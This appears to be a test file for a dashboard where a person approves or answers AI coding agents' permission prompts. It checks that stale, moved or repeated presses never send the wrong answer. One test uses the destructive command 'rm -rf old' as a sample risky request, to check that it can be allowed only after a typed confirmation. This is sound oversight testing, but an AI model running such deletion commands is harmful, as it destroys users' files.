"""Answering on the board. The rules are in docs/spec/agent-board.md, "답하는 동안 지킬 것"."""
import json
import os
import re
import time
from pathlib import Path

import pytest

from stoner import lanes, mailbox, remote, tasks, top_history, waittab
from tests.test_remote import dialog
from tests.test_top_board import _pr, _turn
from tests.test_top_board_page import _card, _open, _refresh
from tests.test_top_web import _claude_session, browser_api, dispatcher_page, seeded  # noqa: F401  (fixtures)

pytestmark = pytest.mark.parametrize("browser_api", [True], indirect=True)  # the personal, writable dashboard
QUIET = 800  # longer than a button has to stay in one place (QUIET in board-answer.js)


@pytest.fixture
def delivered(monkeypatch):
    """What reached a terminal, as (token, answer). A delivered answer closes its question, like the real one."""
    found = []

    def deliver(conn, row, answer, now):
        found.append((row["token"], answer))
        with conn:
            conn.execute("UPDATE remote_ask SET state='done', answered_at=?, answer=? WHERE token=?", (now, answer, row["token"]))
        return "Delivered"

    monkeypatch.setattr(remote, "_answer", lambda conn, row, answer, now, **_: (deliver(conn, row, answer, now), None))
    monkeypatch.setattr(remote, "_type_answer", deliver)
    return found


def _ask(conn, sid, token, ago=60, kind="permission", summary="ls", options=None, danger=None):
    now = time.time()
    with conn:
        if not conn.execute("SELECT 1 FROM agent_session WHERE session_id=?", (sid,)).fetchone():
            _claude_session(conn, sid, now, sid)
            tasks.add(conn, f"Work of {sid}", now, owner=sid)
        conn.execute("INSERT INTO remote_ask(token,session_id,kind,tool_name,summary,options,danger,state,created_at,wait_key) VALUES(?,?,?,?,?,?,?,'sent',?,?)",
                     (token, sid, kind, "Bash" if kind == "permission" else None, summary, json.dumps(options) if options else None, danger, now - ago, token))
        if kind != "question":  # the prompt in the tab: its wait stays open until the tool ends, also after the answer
            conn.execute("INSERT OR REPLACE INTO session_wait(session_id,since,reason,tool_use_id) VALUES(?,?,?,?)",
                         (sid, now - ago, "permission" if kind == "permission" else "question", token))


def _boxes(page, *sids):
    """Where the cards are, at one moment: a card that is drawn again between two steps of bounding_box() has no box."""
    return page.evaluate("sids => sids.map(sid => { const r = document.querySelector(`#board [data-card='session:${sid}']`).getBoundingClientRect(); return [r.x, r.y, r.width, r.height]; })", list(sids))


def _transcript(sid, rows):
    top_history._paths.clear()
    folder = Path(os.environ["HOME"]) / ".claude/projects/unit"
    folder.mkdir(parents=True, exist_ok=True)
    (folder / f"{sid}.jsonl").write_text("".join(json.dumps({
        "sessionId": sid, "timestamp": f"2026-12-10T05:03:{n:02}Z", "type": role, "message": {"role": role, "content": text}, **(more[0] if more else {})}) + "\n"
        for n, (role, text, *more) in enumerate(rows)))


def _close(conn, token, state="stale"):
    with conn:
        conn.execute("UPDATE remote_ask SET state=? WHERE token=?", (state, token))
        conn.execute("UPDATE session_wait SET cleared_at=? WHERE tool_use_id=?", (time.time(), token))


def _button(scope, name):
    return scope.get_by_role("button", name=name, exact=True)


@pytest.mark.parametrize("replaced", [True, False])
def test_a_press_never_answers_the_question_that_took_its_place(dispatcher_page, seeded, delivered, replaced):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90, summary="first command")
    _ask(conn, "b", "b-1", 30, summary="command of b")
    _open(page)
    card = _card(page, "session:a")
    _button(card, "Allow").hover()
    page.wait_for_timeout(QUIET)
    page.mouse.down()
    _close(conn, "a-1")  # it expired, and perhaps the same agent already asks the next thing
    if replaced:
        _ask(conn, "a", "a-2", 90, summary="second command")
    _refresh(page)
    expect(card).to_contain_text("first command")  # what is under the pointer is what was read
    page.evaluate("""() => {
      window.columns = new Set();
      const look = () => {
        window.columns.add(document.querySelector('[data-card="session:a"]')?.closest("[data-column]").dataset.column);
        requestAnimationFrame(look);
      };
      look();
    }""")
    page.mouse.up()
    expect(card).to_contain_text("Not delivered: Allow. The question closed or changed in the meantime.")
    if replaced:
        expect(card).to_contain_text("second command")
    else:
        expect(card.locator(".answer")).to_have_count(0)
    page.mouse.down()  # at once, in the same place
    page.mouse.up()
    assert page.evaluate("() => [...window.columns]") == ["mine"]  # also while the answer was on its way, not for one frame
    page.wait_for_timeout(QUIET)
    _refresh(page)
    assert delivered == []
    states = dict(conn.execute("SELECT token, state FROM remote_ask"))
    assert states["b-1"] == "sent" and states.get("a-2", "sent") == "sent"
    pane = page.locator("#board-pane")
    expect(pane).to_be_hidden()  # the second press did nothing: the title of the card is where the button had been
    if replaced:
        card.locator(".open").click()
        expect(pane.locator(".ask")).to_be_focused()
        page.wait_for_timeout(QUIET)
        _button(pane, "Allow").click()
        expect(card).to_contain_text("You answered: Allow")
        assert delivered == [("a-2", "y")]


def test_an_answer_that_meets_a_permission_prompt_says_that_the_question_closed(dispatcher_page, seeded, delivered):
    """The server may take a short answer for a yes or a no (maybeDecision). To press Send again, as in a chat, would never end."""
    page, expect = dispatcher_page
    conn, _ = seeded
    since = time.time() - 60
    waittab.mark(conn, "web-sid", lanes.ASK_REASON, since, move=False)
    _open(page)
    card = page.locator("#board [data-card]").filter(has=page.locator("textarea")).first
    card.locator("textarea").fill("blue")
    page.wait_for_timeout(QUIET)
    waittab.mark(conn, "web-sid", "permission", time.time(), move=False, tool_use_id="x")
    card.locator("textarea").press("Enter")
    expect(page.locator("#board")).to_contain_text("The question closed or changed in the meantime.")
    assert conn.execute("SELECT COUNT(*) FROM message WHERE sender='user' AND body='blue'").fetchone()[0] == 0


def test_text_for_a_closed_question_is_kept_but_never_sent_to_the_next_one(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", kind="question", summary="Which name?")
    _open(page)
    card = _card(page, "session:a")
    card.locator("textarea").fill("half an answer")
    _close(conn, "a-1")
    _ask(conn, "a", "a-2", kind="question", summary="Delete it?")
    _refresh(page)
    expect(card).to_contain_text("Delete it?")
    left, new = card.locator(".answer.left"), card.locator(".answer:not(.left)")
    expect(new.locator("textarea")).to_have_value("")
    expect(_button(new, "Send answer")).to_be_disabled()
    expect(left).to_contain_text('The question closed before you sent this: "Which name?"')
    expect(left.locator("textarea")).to_have_value("half an answer")
    expect(left.locator("textarea")).to_be_focused()  # the hand is still there
    page.keyboard.type(", and more")
    page.keyboard.press("Enter")
    page.wait_for_timeout(QUIET)
    page.reload()
    expect(left.locator("textarea")).to_have_value("half an answer, and more")
    expect(new.locator("textarea")).to_have_value("")
    page.wait_for_timeout(QUIET)
    _button(left, "Send in the chat").click()
    expect(page.locator("#reply-body")).to_have_value('My answer to "Which name?": half an answer, and more')
    expect(page.locator(".answer.left")).to_have_count(0)
    assert delivered == []


def test_a_double_press_answers_one_card_which_keeps_its_place(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    for n, sid in enumerate("abc"):
        _ask(conn, sid, f"{sid}-1", 90 - n, summary=f"command {sid}")
    _open(page)
    expect(page.locator('[data-column="mine"] .name span')).to_have_text("3")
    first = _card(page, "session:a")
    page.wait_for_timeout(QUIET)
    places = _boxes(page, "a", "b")
    _button(first, "Allow").dblclick()
    expect(first).to_contain_text("You answered: Allow")
    expect(page.locator('[data-column="mine"] .name span')).to_have_text("2")
    assert _boxes(page, "a", "b") == places
    assert delivered == [("a-1", "y")]
    page.wait_for_timeout(5500)  # the pointer rests on the next question: nothing leaves, so nothing moves under it
    expect(_card(page, "session:a", "mine")).to_be_visible()
    assert _boxes(page, "a", "b") == places
    page.mouse.move(5, 5)
    expect(_card(page, "session:a", "mine")).to_have_count(0, timeout=7000)
    expect(_card(page, "session:a", "work")).to_be_visible()  # it went on working
    assert delivered == [("a-1", "y")]


def test_a_new_question_is_announced_until_it_is_seen(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    for n in range(9):
        _ask(conn, f"s{n}", f"t{n}", 500 - n)
    _open(page)
    expect(page.locator("#board-new")).to_be_hidden()
    _ask(conn, "late", "late-1", 1, summary="late command")
    _refresh(page)
    expect(page).to_have_title("(10) stoner top")
    expect(_card(page, "session:late", "mine")).to_be_attached()  # never folded away
    news = page.locator("#board-new")
    expect(news).to_have_text("Show 1 new question")
    news.click()
    expect(_card(page, "session:late").locator(".ask")).to_be_focused()
    expect(_card(page, "session:late")).to_be_in_viewport()
    expect(news).to_be_hidden()
    page.keyboard.press("Enter")
    page.wait_for_timeout(QUIET)
    assert delivered == []


def test_the_focus_never_lands_on_an_answer(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    for n, sid in enumerate("ab"):
        _ask(conn, sid, f"{sid}-1", 90 - n, summary=f"command {sid}")
    _open(page)
    second = _card(page, "session:b")
    page.wait_for_timeout(QUIET)
    _button(second, "Deny").focus()
    for _ in range(4):
        page.keyboard.down("Enter")
    page.keyboard.up("Enter")
    expect(second.locator(".said")).to_be_focused()
    expect(second).to_contain_text("You answered: Deny")
    page.wait_for_timeout(QUIET)
    page.keyboard.press("Enter")
    page.wait_for_timeout(200)
    assert delivered == [("b-1", "n")]


def test_an_enter_held_since_before_never_presses_an_answer(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1")
    _open(page)
    card = _card(page, "session:a")
    card.locator(".ask").focus()
    page.wait_for_timeout(QUIET)  # long after the card settled, so only the repeat is refused
    page.keyboard.down("Enter")
    _button(card, "Allow").focus()
    for _ in range(3):
        page.keyboard.down("Enter")
    page.keyboard.up("Enter")
    page.wait_for_timeout(200)
    assert delivered == []
    page.keyboard.press("Enter")  # a new press is an answer
    expect(card).to_contain_text("You answered: Allow")
    assert delivered == [("a-1", "y")]


def test_a_message_to_the_agent_is_never_its_answer(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    with conn:
        _turn(conn, "web-sid", time.time() - 60)
    _open(page)
    _card(page, "session:web-sid").locator(".open").click()
    pane, message = page.locator("#board-pane"), page.locator("#reply-body")
    expect(pane.locator("h2")).to_be_focused()
    message.fill("just a remark")
    _ask(conn, "web-sid", "q-1", 5, kind="question", summary="Shall I delete it?")
    _refresh(page)
    answer = pane.locator(".request textarea")
    expect(answer).to_be_visible()
    expect(answer).to_have_value("")
    expect(message).to_have_value("just a remark")
    expect(message).to_be_focused()
    expect(message).to_have_attribute("placeholder", "Something else to tell it")  # nobody should answer here
    expect(_card(page, "session:web-sid").locator(".answer")).to_have_count(0)  # answered in one place only
    message.press("Enter")
    expect(message).to_have_value("")
    assert conn.execute("SELECT body FROM message WHERE sender='user'").fetchall() == [("just a remark",)]
    assert delivered == []
    page.wait_for_timeout(QUIET)
    answer.fill("no")
    answer.press("Enter")
    expect(pane.locator(".said")).to_have_text("You answered: no")
    expect(pane.locator(".said")).to_be_focused()
    _refresh(page)
    expect(_card(page, "session:web-sid", "work")).to_be_visible(timeout=9000)  # the board went on
    expect(pane.locator(".said")).to_have_text("You answered: no")  # the chat still says what was sent
    expect(pane.locator(".request")).to_have_count(0)
    assert delivered == [("q-1", "no")]


def test_a_redraw_keeps_the_text_the_caret_and_a_syllable_in_progress(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", kind="question", summary="Which name?")
    _open(page)
    field = _card(page, "session:a").locator("textarea")
    field.fill("abcdef")
    field.evaluate("el => el.setSelectionRange(2, 4)")
    _ask(conn, "b", "b-1", 5)
    _refresh(page)
    expect(_card(page, "session:b", "mine")).to_be_visible()
    expect(field).to_be_focused()
    assert field.evaluate("el => [el.value, el.selectionStart, el.selectionEnd]") == ["abcdef", 2, 4]
    field.evaluate("el => { window.typing = el; el.dispatchEvent(new CompositionEvent('compositionstart', {bubbles: true})); }")
    _ask(conn, "c", "c-1", 4)
    _refresh(page)
    assert page.evaluate("window.typing.isConnected") and _card(page, "session:c").count() == 0
    field.evaluate("el => el.dispatchEvent(new CompositionEvent('compositionend', {bubbles: true}))")
    expect(_card(page, "session:c", "mine")).to_be_visible()
    expect(field).to_have_value("abcdef")
    assert delivered == []


def test_the_chat_covers_the_board_with_a_sheet_that_answers_nothing(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90)
    _ask(conn, "b", "b-1", 80)
    _open(page, 1100, 760)
    allow = _button(_card(page, "session:a"), "Allow").bounding_box()
    _card(page, "session:b").locator(".open").click()
    pane = page.locator("#board-pane")
    expect(pane).to_be_visible()
    assert page.evaluate("document.getElementById('board').inert && document.getElementById('desk').inert")
    _ask(conn, "late", "late-1", 1)
    _refresh(page)
    expect(_button(pane, "1 new question")).to_be_visible()  # also while the board is covered
    page.mouse.click(allow["x"] + 5, allow["y"] + 5)
    expect(pane).to_be_hidden()
    assert page.evaluate("!document.getElementById('board').inert && !document.getElementById('desk').inert")
    assert delivered == []
    _card(page, "session:b").locator(".open").click()
    page.keyboard.press("Escape")
    expect(pane).to_be_hidden()
    expect(_card(page, "session:b").locator(".open")).to_be_focused()


def test_a_risky_command_is_allowed_only_in_the_chat(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", summary="rm -rf old", danger="delete")
    _open(page)
    card, pane = _card(page, "session:a"), page.locator("#board-pane")
    expect(_button(card, "Deny")).to_be_visible()
    expect(_button(card, "Allow")).to_have_count(0)
    _button(card, "Allow in the chat").click()
    expect(pane.locator(".request .ask")).to_be_focused()
    allow, typed = _button(pane, "Allow"), pane.locator(".request input:not(.deny-why)")
    expect(allow).to_be_disabled()
    typed.fill("yes")
    expect(allow).to_be_disabled()
    typed.fill("allow")
    _ask(conn, "b", "b-1", 5)
    _refresh(page)
    expect(typed).to_have_value("allow")
    page.wait_for_timeout(QUIET)
    allow.click()
    expect(pane.locator(".said")).to_contain_text("You answered: Allow")
    assert delivered == [("a-1", "y")]
    page.wait_for_timeout(QUIET)
    _button(pane, "Next question: Work of b").click()  # stays until the chat closes
    expect(pane.locator("h2")).to_have_text("Work of b")


def test_an_answer_that_did_not_arrive_keeps_its_text(dispatcher_page, seeded, delivered, monkeypatch):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", kind="question", summary="Which name?")
    _open(page)
    card = _card(page, "session:a")
    field, sent = card.locator("textarea"), []
    page.on("request", lambda request: request.method == "POST" and request.url.endswith("/answer") and sent.append(request.headers["x-stoner-request"]))
    monkeypatch.setattr(remote, "_type_answer", lambda *_: "The tab is busy")
    page.wait_for_timeout(QUIET)
    field.fill("blue")
    field.press("Enter")
    expect(card.locator(".refused")).to_have_text("The tab is busy")
    expect(field).to_have_value("blue")
    page.route("**/answer", lambda route: route.abort())
    page.wait_for_timeout(QUIET)
    _button(card, "Send answer").click()
    expect(card.locator(".refused")).to_contain_text("It is unknown whether this arrived")
    page.unroute("**/answer")
    monkeypatch.setattr(remote, "_type_answer", lambda conn, row, answer, now: delivered.append(answer) or "Delivered")
    page.wait_for_timeout(QUIET)
    _button(card, "Send answer").click()
    page.wait_for_function("() => document.querySelector('.refused')")
    assert sent[1] == sent[2] != sent[0]  # the same answer again is the same request
    assert delivered == ["blue"]


def test_choices_and_the_way_back_to_other_pages(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, tid = seeded
    _ask(conn, "web-sid", "a-1", kind="choice", summary="How many?", options=["24", "48"])
    _open(page)
    card = _card(page, "session:web-sid")
    page.wait_for_timeout(QUIET)
    _button(card, "48").click()
    expect(card).to_contain_text("You answered: 48")
    assert delivered == [("a-1", "2")]
    page.wait_for_timeout(QUIET)
    card.locator(".open").click()
    expect(page.locator("#board-pane #conversation")).to_be_visible()
    _button(page.locator("#board-pane"), f"About task #{tid}").click()
    expect(page.locator("#board-pane #conversation")).to_be_visible()  # it unfolds above the chat, and only its link leaves the board
    _button(page.locator("#board-pane"), "Show in the task list").click()
    expect(page.locator("#detail #conversation")).to_be_visible()  # the same chat, back on its own page
    expect(page.locator("#board-pane")).to_be_hidden()


def _reply_question(conn, tid, body, ago):
    """The worker asked in a reply to its handoff. Its turn is over, so there is no prompt and no token."""
    now = time.time()
    with conn:
        handoff = conn.execute("SELECT handoff_id FROM task WHERE id=?", (tid,)).fetchone()[0]
        if not handoff:
            handoff = mailbox.send(conn, kind="handoff", sender="desk", to_type="session", to_value="web-sid", body="Do it", now=now - 900)
            conn.execute("UPDATE task SET handoff_id=? WHERE id=?", (handoff, tid))
            conn.execute("INSERT INTO assignment(task_id,epoch,session_id,handoff_id,assigned_at,verified_dispatcher_handoff_id) "
                         "VALUES(?,1,'web-sid',?,?,?) ON CONFLICT DO UPDATE SET handoff_id=excluded.handoff_id, "
                         "verified_dispatcher_handoff_id=excluded.verified_dispatcher_handoff_id", (tid, handoff, now - 900, handoff))
        reply = mailbox.send(conn, kind="reply", sender="web-sid", to_type="session", to_value="desk", reply_to=handoff, body=body, now=now - ago)
        conn.execute("UPDATE session_wait SET cleared_at=? WHERE session_id='web-sid'", (now,))
    waittab.mark(conn, "web-sid", lanes.REPLY_REASON, now - ago, move=False, reply_id=reply)
    return reply


def test_a_question_asked_in_a_reply_gets_its_own_answer(dispatcher_page, seeded):
    page, expect = dispatcher_page
    conn, tid = seeded
    first = _reply_question(conn, tid, "Blue or green?", 60)
    _ask(conn, "other", "other-1", 5)
    _open(page)
    card = _card(page, "session:web-sid", "mine")
    expect(card.locator(".ask")).to_contain_text("Blue or green?")
    card.locator("textarea").fill("Blue")
    page.wait_for_timeout(QUIET)
    second = _reply_question(conn, tid, "Delete the old one?", 5)  # asked before the page refreshed
    card.locator("textarea").press("Enter")
    expect(card).to_contain_text("Delete the old one?")
    answers = "SELECT body, reply_to FROM message WHERE sender='user'"
    assert conn.execute(answers).fetchall() == []
    expect(card.locator(".left textarea")).to_have_value("Blue")
    field = card.locator(".answer:not(.left) textarea")
    expect(field).to_have_value("")
    page.wait_for_timeout(QUIET)
    field.fill("Yes")
    field.press("Enter")
    expect(card).to_contain_text("You answered: Yes")
    assert conn.execute(answers).fetchall() == [("Yes", second)] and first != second
    card.hover()  # another card waits, so this one stays while the mouse is on it
    for _ in range(2):
        _refresh(page)
    expect(card).to_contain_text("You answered: Yes")  # beside the text that was not sent
    expect(card.locator(".left textarea")).to_have_value("Blue")
    assert conn.execute("SELECT count(*) FROM session_wait WHERE session_id='web-sid' AND cleared_at IS NULL").fetchone()[0] == 0


def test_a_prompt_without_a_recorded_question_is_answered_on_its_screen(dispatcher_page, seeded, monkeypatch):
    from stoner import adapters
    page, expect = dispatcher_page
    conn, _ = seeded
    screen, sent = [dialog("touch a.txt")], []
    monkeypatch.setattr(remote, "_surface", lambda conn, sid, ask=None: adapters.Term("cmux", "surface:9"))
    monkeypatch.setattr(remote, "_screen", lambda t, lines=40: screen[0])
    monkeypatch.setattr(remote, "_cmux", lambda *args: sent.append(args) or True)
    now = time.time()
    with conn:
        _claude_session(conn, "tab", now, "Tab")
        conn.execute("INSERT INTO session_wait(session_id,since,reason) VALUES('tab',?,'permission')", (now - 30,))
    _open(page)
    _button(_card(page, "session:tab"), "Read the screen and answer").click()
    pane = page.locator("#board-pane")
    expect(pane.locator(".request pre")).to_contain_text("Do you want to proceed?")
    page.wait_for_timeout(QUIET)
    screen[0] = dialog("touch b.txt")  # it changed after it was read
    _button(pane, "1. Yes").click()
    expect(pane.locator(".request pre")).to_contain_text("touch b.txt")
    assert sent == []


def test_a_terminal_that_moved_on_is_not_reported_as_answered(dispatcher_page, seeded, monkeypatch):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90, kind="choice", summary="How many?", options=["24", "48"])

    def moved_on(conn, row, answer, now, **_):
        _close(conn, row["token"])
        return "That session already moved on", None

    monkeypatch.setattr(remote, "_answer", moved_on)
    _open(page)
    card = _card(page, "session:a", "mine")
    page.wait_for_timeout(QUIET)
    _button(card, "24").click()
    expect(card).to_contain_text("Not delivered: 24. That session already moved on")
    expect(page.locator("#board")).not_to_contain_text("You answered")
    expect(page.locator("#board-log summary")).to_contain_text("Not delivered: 24")
    page.mouse.move(5, 5)
    expect(card).to_have_count(0, timeout=7000)  # then it goes where the ledger puts it
    expect(_card(page, "session:a", "work")).to_be_visible()


def _aim(page, button):
    """Rest the pointer on a button that has been there for a while."""
    page.wait_for_timeout(QUIET)
    box = button.bounding_box()
    page.mouse.move(box["x"] + min(40, box["width"] / 2), box["y"] + box["height"] / 2)
    return box["y"]


def _press(page):
    page.mouse.down()
    page.mouse.up()


@pytest.mark.parametrize("what", ["notice", "chat"])
def test_a_button_that_has_just_moved_takes_no_press(dispatcher_page, seeded, delivered, what):
    page, expect = dispatcher_page
    conn, _ = seeded
    # Long options take a line each. Wherever Keep goes, another one takes its place.
    options = [f"{name} the table, with every row and index that it has now" for name in ("Erase", "Keep", "Move", "Copy", "Split", "Rename")]
    _ask(conn, "a", "a-1", 90, kind="choice", summary="How many?", options=options)
    slow, scope = [], _card(page, "session:a")
    _open(page, 1280, 1300)  # room for all options: a list that scrolls moves less
    if what == "chat":
        page.route("**/api/linked/sessions/**", lambda route: slow.append(route))
        # An older browser cache or a longer message box: the room kept for the chat is not its exact size.
        page.add_style_tag(content="#board-pane.loading::after { display: none; }")
        scope.locator(".open").click()
        scope = page.locator("#board-pane")
    if what == "notice":
        page.route("**/api/board**", lambda route: route.abort())
        _refresh(page)
        expect(page.locator("#status")).to_be_visible()
    keep = _button(scope, options[1])
    was = _aim(page, keep)
    if what == "notice":
        page.unroute("**/api/board**")
        _refresh(page)
    else:
        slow[0].continue_()
        page.wait_for_function("() => document.querySelector('#reply-compose').getClientRects().length")
    assert abs(keep.bounding_box()["y"] - was) > 10
    _press(page)
    page.wait_for_timeout(300)
    assert delivered == []
    _aim(page, keep)
    _press(page)
    expect(page.locator("#board-stage .said").first).to_contain_text("You answered: Keep")
    assert delivered == [("a-1", "2")]


@pytest.mark.parametrize("clock", ["1e12 + performance.now()", "performance.now() - 1e12"])
def test_a_press_with_a_time_from_another_clock_is_measured_by_the_page(dispatcher_page, seeded, delivered, clock):
    """WebKit gave the mouse such times in a test. Every button took a press at once, so a yes could reach another question."""
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1")
    _open(page)
    page.evaluate(f"Object.defineProperty(Event.prototype, 'timeStamp', {{get: () => {clock}}})")
    allow = _button(_card(page, "session:a"), "Allow")
    _aim(page, allow)
    page.evaluate("document.querySelector('[data-card=\"session:a\"]').style.marginTop = '8px'")
    page.wait_for_timeout(200)
    _press(page)
    page.wait_for_timeout(300)
    assert delivered == []
    _aim(page, allow)
    _press(page)
    expect(_card(page, "session:a")).to_contain_text("You answered: Allow")
    assert delivered == [("a-1", "y")]


def test_scrolling_to_a_button_does_not_hold_it_back(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    for n in range(12):
        _ask(conn, f"s{n:02}", f"t{n}", 500 - n, summary="ls")
    _open(page)
    last = _card(page, "session:s11")
    page.wait_for_timeout(QUIET)
    body = page.locator('[data-column="mine"] .body')
    body.hover()
    body.evaluate("el => { el.scrollTop = 0; }")
    page.wait_for_timeout(QUIET)
    page.mouse.wheel(0, 5000)
    page.wait_for_function("() => { const el = document.querySelector('[data-column=\"mine\"] .body'); return el.scrollTop + el.clientHeight >= el.scrollHeight - 1; }")
    box = _button(last, "Allow").bounding_box()
    page.mouse.click(box["x"] + 10, box["y"] + 10)
    expect(last).to_contain_text("You answered: Allow")
    assert delivered == [("t11", "y")]


@pytest.fixture
def terminal(monkeypatch, seeded):
    """A tab with a prompt that is not in the ledger. A key answers it, and the next prompt appears."""
    from stoner import adapters
    conn, _ = seeded
    state = {"screen": dialog("touch a.txt"), "next": None, "keys": []}

    def key(*args):
        state["keys"].append(state["screen"].splitlines()[2].strip("│ "))
        state["screen"] = state["next"] or state["screen"]
        return True

    monkeypatch.setattr(remote, "_surface", lambda conn, sid, ask=None: adapters.Term("cmux", "surface:9"))
    monkeypatch.setattr(remote, "_screen", lambda t, lines=40: state["screen"])
    monkeypatch.setattr(remote, "_cmux", key)
    now = time.time()
    with conn:
        _claude_session(conn, "tab", now, "Tab")
        conn.execute("INSERT INTO session_wait(session_id,since,reason) VALUES('tab',?,'permission')", (now - 30,))
    return state


NEXT = dialog("touch b.txt")


@pytest.mark.parametrize("place", ["board", "responses"])
@pytest.mark.parametrize("accepted", [True, False])
def test_the_next_terminal_prompt_does_not_take_the_second_click(dispatcher_page, terminal, place, accepted):
    page, expect = dispatcher_page
    _open(page)
    if place == "board":
        _button(_card(page, "session:tab"), "Read the screen and answer").click()
        scope = page.locator("#board-pane .request")
    else:
        page.evaluate("openView('responses')")
        page.locator(".row-title").first.click()
        scope = page.locator("#reply-requests")
        scope.locator(".tab-screen > button").first.click()
    expect(scope.locator("pre")).to_contain_text("a.txt")
    _aim(page, _button(scope, "1. Yes"))
    terminal["next" if accepted else "screen"] = NEXT  # after this key, or before it
    _press(page)
    expect(scope.locator("pre")).to_contain_text("touch b.txt")
    _press(page)
    page.wait_for_timeout(300)
    assert terminal["keys"] == (["touch a.txt"] if accepted else [])


@pytest.mark.parametrize("fails", [True, False])
def test_the_message_box_never_belongs_to_the_card_before(dispatcher_page, seeded, delivered, fails):
    page, expect = dispatcher_page
    conn, _ = seeded
    for n, sid in enumerate("ab"):
        _ask(conn, sid, f"{sid}-1", 90 - n, summary=f"command {sid}")
    _open(page)
    message, held = page.locator("#reply-body"), []
    _card(page, "session:a").locator(".open").click()
    message.fill("for a")
    page.route("**/api/linked/sessions/a", lambda route: held.append(route))
    _ask(conn, "c", "c-1", 5)
    _refresh(page)  # reads the chat of a again, and that comes late
    page.wait_for_timeout(300)
    assert len(held) == 1
    page.route("**/api/linked/sessions/b", lambda route: route.abort() if fails else held.append(route))
    page.wait_for_timeout(QUIET)  # the open chat moved the cards
    _card(page, "session:b").locator(".open").click()
    expect(page.locator("#board-pane h2")).to_have_text("Work of b")
    expect(message).to_be_hidden()
    page.wait_for_timeout(300)
    held[0].continue_()
    page.wait_for_timeout(500)
    expect(message).to_be_hidden()
    page.unroute("**/api/linked/sessions/b")
    for route in held[1:]:
        route.continue_()
    _refresh(page)
    expect(message).to_be_visible()
    expect(message).to_have_value("")
    message.fill("this one is only for b")
    message.press("Enter")
    expect(message).to_have_value("")
    assert conn.execute("SELECT to_value, body FROM message WHERE sender='user'").fetchall() == [("b", "this one is only for b")]
    page.unroute("**/api/linked/sessions/a")
    _card(page, "session:a").locator(".open").click()
    expect(message).to_have_value("for a")


def test_an_answer_that_returns_does_not_break_a_syllable_or_a_press(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90, summary="command a")
    _ask(conn, "b", "b-1", 30, kind="question", summary="Which name?")
    _ask(conn, "c", "c-1", 20, summary="command c")
    _open(page)
    a, b, c = (_card(page, f"session:{sid}") for sid in "abc")
    page.wait_for_timeout(QUIET)
    held, keyboard = [], page.context.new_cdp_session(page)
    page.route("**/answer", lambda route: held.append(route))
    _button(a, "Allow").click()
    field = b.locator("textarea")
    field.click()
    keyboard.send("Input.imeSetComposition", {"text": "하", "selectionStart": 1, "selectionEnd": 1})
    field.dispatch_event("keydown", {"key": "Enter", "isComposing": True})  # it only ends the syllable
    expect(b).not_to_contain_text("Sending")
    held.pop().continue_()
    page.wait_for_timeout(600)
    keyboard.send("Input.imeSetComposition", {"text": "한", "selectionStart": 1, "selectionEnd": 1})
    keyboard.send("Input.insertText", {"text": "한"})
    expect(field).to_have_value("한")
    expect(field).to_be_focused()
    expect(a).to_contain_text("You answered: Allow")  # drawn as soon as the syllable is complete
    assert delivered == [("a-1", "y")]
    page.wait_for_timeout(QUIET)
    field.press("Enter")
    expect(b).to_contain_text("Sending")
    _aim(page, _button(c, "Deny"))
    page.mouse.down()
    held.pop().continue_()
    page.unroute("**/answer")
    page.wait_for_timeout(600)
    page.mouse.up()  # b's answer returned during this press
    expect(c).to_contain_text("You answered: Deny")
    assert delivered == [("a-1", "y"), ("b-1", "한"), ("c-1", "n")]


def test_an_answer_whose_receipt_was_lost_is_not_called_undelivered(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1")
    _open(page)
    card = _card(page, "session:a", "mine")
    page.wait_for_timeout(QUIET)

    def lose(route):
        route.fetch()
        route.abort()

    page.route("**/answer", lose)
    _button(card, "Allow").click()
    expect(card).to_contain_text("It is unknown whether this arrived: Allow.")
    expect(card).not_to_contain_text("Not delivered")
    expect(card.locator(".answer")).to_have_count(0)
    assert delivered == [("a-1", "y")]


def test_the_chat_of_a_card_that_left_offers_no_second_answer(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    now = time.time()
    with conn:
        _claude_session(conn, "loose", now, "Loose")  # no task
        conn.execute("INSERT INTO remote_ask(token,session_id,kind,tool_name,summary,state,created_at) "
                     "VALUES('l-1','loose','permission','Bash','ls','sent',?)", (now - 60,))
    _open(page)
    _card(page, "session:loose").locator(".open").click()
    pane = page.locator("#board-pane")
    page.wait_for_timeout(QUIET)
    _button(pane, "Allow").click()
    expect(pane.locator(".line").first).to_contain_text("Resting")  # the agent is still open, and so is its chat
    expect(pane.locator(".said")).to_contain_text("You answered: Allow")
    expect(pane.locator(".answer")).to_have_count(0)
    with conn:
        conn.execute("UPDATE agent_session SET ended_at=? WHERE session_id='loose'", (time.time(),))
    _refresh(page)
    expect(pane).to_contain_text("This card has left the board.")
    expect(pane.locator(".said")).to_contain_text("You answered: Allow")
    expect(pane.locator(".answer")).to_have_count(0)
    assert delivered == [("l-1", "y")]


def test_typing_goes_on_in_the_same_card_when_its_question_is_replaced(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90, summary="command a")
